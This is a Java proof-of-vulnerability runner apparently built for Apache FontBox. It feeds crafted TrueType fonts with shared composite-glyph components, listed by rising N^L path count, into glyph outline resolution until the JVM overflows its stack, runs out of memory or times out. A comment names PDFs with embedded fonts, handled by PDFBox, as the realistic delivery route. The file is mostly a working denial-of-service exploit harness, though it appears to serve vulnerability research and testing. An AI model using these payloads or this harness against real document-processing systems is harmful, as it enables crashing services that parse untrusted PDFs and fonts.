package io.github.ssc_fort.pov.fontbox;

import org.apache.fontbox.ttf.CmapLookup;
import org.apache.fontbox.ttf.GlyphData;
import org.apache.fontbox.ttf.TTFParser;
import org.apache.fontbox.ttf.TrueTypeFont;

import java.awt.geom.GeneralPath;
import java.awt.geom.PathIterator;
import java.io.ByteArrayInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.ByteArrayOutputStream;

/**
 * Standalone runner for the composite-glyph DAG PoV (fontbox), file-payload route. It escalates
 * through the committed payloads in increasing path count, consuming (resolving the outline of)
 * each, until one of three failure conditions ends the run: (1) a StackOverflowError, (2) an
 * OutOfMemoryError -- NOT caught, they crash the JVM; or (3) the {@link #TIMEOUT_MILLIS} deadline --
 * a watchdog prints "timeout reached" and stops.
 *
 * <p>Each payload is a TrueType font whose composite glyphs share components, so the outline has
 * N^L paths while the file grows linearly in N and L. Parsing is cheap and flat; the cost is all in
 * {@code GlyphData.getPath()}, which walks every point through the shared graph. The realistic
 * vector is a PDF with the font embedded, since fontbox ships inside PDFBox.
 *
 * Run: mvn -q compile exec:java
 */
public final class Main {

    /** Hard wall-clock timeout for the whole run. */
    public static final long TIMEOUT_MILLIS = 60_000; // one minute

    /** Committed payloads, ordered by path count (N^L). */
    static final String[] PAYLOADS = {
            "dag_N5_L2.ttf",   // 25
            "dag_N5_L3.ttf",   // 125
            "dag_N5_L4.ttf",   // 625
            "dag_N10_L3.ttf",  // 1,000
            "dag_N5_L5.ttf",   // 3,125
            "dag_N10_L4.ttf",  // 10,000
            "dag_N5_L6.ttf",   // 15,625
            "dag_N20_L4.ttf",  // 160,000
            "dag_N20_L5.ttf",  // 3,200,000
            "dag_N50_L4.ttf",  // 6,250,000
            "dag_N50_L5.ttf",  // 312,500,000
    };

    private Main() {}

    public static void main(String[] args) {
        Thread watchdog = new Thread(() -> {
            try {
                Thread.sleep(TIMEOUT_MILLIS);
            } catch (InterruptedException e) {
                return;
            }
            System.out.println("timeout reached");
            System.out.flush();
            Runtime.getRuntime().halt(3);      // stop the program immediately
        }, "timeout");
        watchdog.setDaemon(true);
        watchdog.start();

        // Escalate from the smallest payload. SOF/OOM are Errors -> not caught -> crash.
        for (int depth = 1; ; depth++) {
            long beforeGeneration = System.nanoTime();
            byte[] input = generate(depth);
            long afterGeneration = System.nanoTime();
            long beforeConsumption = afterGeneration;
            try {
                consume(input);
                long afterConsumption = System.nanoTime();
                System.out.printf("input at level %,d is %,d bytes, generated in %,dms and consumed in %,dms%n",
                        depth, input.length,
                        (afterGeneration - beforeGeneration) / 1_000_000,
                        (afterConsumption - beforeConsumption) / 1_000_000);
            } catch (Exception e) {
                // a benign per-depth exception is not one of the three failure conditions; keep going
            }
        }
    }

    /**
     * Generate some potentially vulnerable input at a given level: the level-th committed payload.
     * Past the end of the list the largest is reused, so escalation continues to the oracle.
     */
    static byte[] generate(int level) {
        String name = PAYLOADS[Math.min(Math.max(1, level), PAYLOADS.length) - 1];
        try (InputStream in = Main.class.getResourceAsStream("/payloads/" + name)) {
            if (in == null) throw new IllegalStateException("payload not on classpath: " + name);
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            for (int n; (n = in.read(buf)) > 0; ) out.write(buf, 0, n);
            return out.toByteArray();
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }

    /** Consume the input: parse the font and resolve the outline, as a renderer would. */
    static void consume(byte[] input) throws Exception {
        TrueTypeFont font = new TTFParser().parseEmbedded(new ByteArrayInputStream(input));
        int gid = -1;
        try {
            CmapLookup cmap = font.getUnicodeCmapLookup();
            if (cmap != null) gid = cmap.getGlyphId(0x41);   // 'A' -- the DAG root
        } catch (Exception ignored) { }

        long sink = 0;
        if (gid > 0) {
            sink += segments(font.getGlyph().getGlyph(gid));
        } else {
            for (int g = 0; g < font.getNumberOfGlyphs(); g++) sink += segments(font.getGlyph().getGlyph(g));
        }
        if (sink == Long.MIN_VALUE) System.out.print("");   // keep the work live
    }

    /** Walk the resolved outline -- this is where the shared components expand per path. */
    private static int segments(GlyphData glyph) {
        if (glyph == null) return 0;
        GeneralPath path = glyph.getPath();
        if (path == null) return 0;
        int n = 0;
        double[] coords = new double[6];
        for (PathIterator it = path.getPathIterator(null); !it.isDone(); it.next()) {
            it.currentSegment(coords);
            n++;
        }
        return n;
    }
}
